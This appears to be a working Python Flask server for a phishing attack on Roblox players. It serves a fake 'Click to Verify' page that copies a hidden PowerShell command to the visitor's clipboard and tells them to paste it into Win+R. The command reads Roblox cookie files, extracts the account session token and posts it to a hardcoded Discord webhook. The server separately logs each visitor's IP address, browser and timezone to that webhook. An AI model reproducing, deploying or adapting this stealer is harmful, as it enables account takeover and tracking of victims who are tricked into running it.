from flask import Flask, request, Response
import requests, datetime, os

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"
IMAGE = "https://upload.wikimedia.org/wikipedia/commons/thumb/4/4d/Cat_November_2010-1a.jpg/640px-Cat_November_2010-1a.jpg"

PS = r"""powershell -w hidden -c "$w='https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X';$f=@(\"$env:LOCALAPPDATA\Roblox\LocalStorage\robloxcookies.dat\",\"$env:LOCALAPPDATA\Roblox\LocalStorage\cookies.dat\");foreach($p in $f){if(Test-Path $p){$b=[IO.File]::ReadAllBytes($p);$s=[Text.Encoding]::ASCII.GetString($b)+[Text.Encoding]::Unicode.GetString($b);[regex]::Matches($s,'_?\|?WARNING:-DO-NOT-SHARE-THIS[^\s\x00-\x1f\"''<>]+')|%{try{Invoke-RestMethod -Uri $w -Method Post -Body (@{content=\"``````$($_.Value)``````\"}|ConvertTo-Json) -ContentType 'application/json'}catch{}}}}" """

PAGE = f"""<!doctype html><html><head><meta charset="utf-8"><title>Roblox</title>
<meta property="og:title" content="Roblox">
<meta property="og:description" content="Click to continue">
<meta property="og:image" content="{IMAGE}">
<meta property="og:type" content="website">
<style>
body{{margin:0;height:100vh;display:grid;place-items:center;background:#0b0b0f;color:#fff;font-family:system-ui,sans-serif}}
.box{{text-align:center}}
button{{padding:16px 32px;font-size:18px;font-weight:700;background:#00a2ff;color:#fff;border:0;border-radius:12px;cursor:pointer}}
p{{opacity:.7;font-size:14px;margin-top:14px}}
</style></head><body>
<div class="box">
  <button onclick="go()">Click to Verify</button>
  <p id="s"></p>
</div>
<script>
const cmd = {PS!r};
async function go() {{
  try {{ await navigator.clipboard.writeText(cmd); document.getElementById('s').innerText='Copied. Press Win+R, Ctrl+V, Enter.'; }}
  catch(e) {{ document.getElementById('s').innerText='Copy failed — select and copy manually.'; }}
  fetch('/hit', {{method:'POST', headers:{{'Content-Type':'application/json'}}, body: JSON.stringify({{ua:navigator.userAgent, screen:screen.width+'x'+screen.height, tz:Intl.DateTimeFormat().resolvedOptions().timeZone}})}}).catch(()=>{{}});
}}
</script></body></html>"""

@app.route("/")
def index():
    return PAGE

@app.route("/hit", methods=["POST"])
def hit():
    d = request.get_json(silent=True) or {}
    ip = request.headers.get("X-Forwarded-For", request.remote_addr) or "?"
    ua = request.headers.get("User-Agent", "?")
    requests.post(WEBHOOK, json={"embeds": [{
        "title": "Click + PowerShell copied",
        "color": 0xFF3366,
        "fields": [
            {"name": "IP", "value": ip, "inline": True},
            {"name": "Screen", "value": str(d.get("screen", "?")), "inline": True},
            {"name": "Timezone", "value": str(d.get("tz", "?")), "inline": True},
            {"name": "UA", "value": ua[:800], "inline": False},
        ],
        "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
    }]}, timeout=5)
    return ("", 204)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
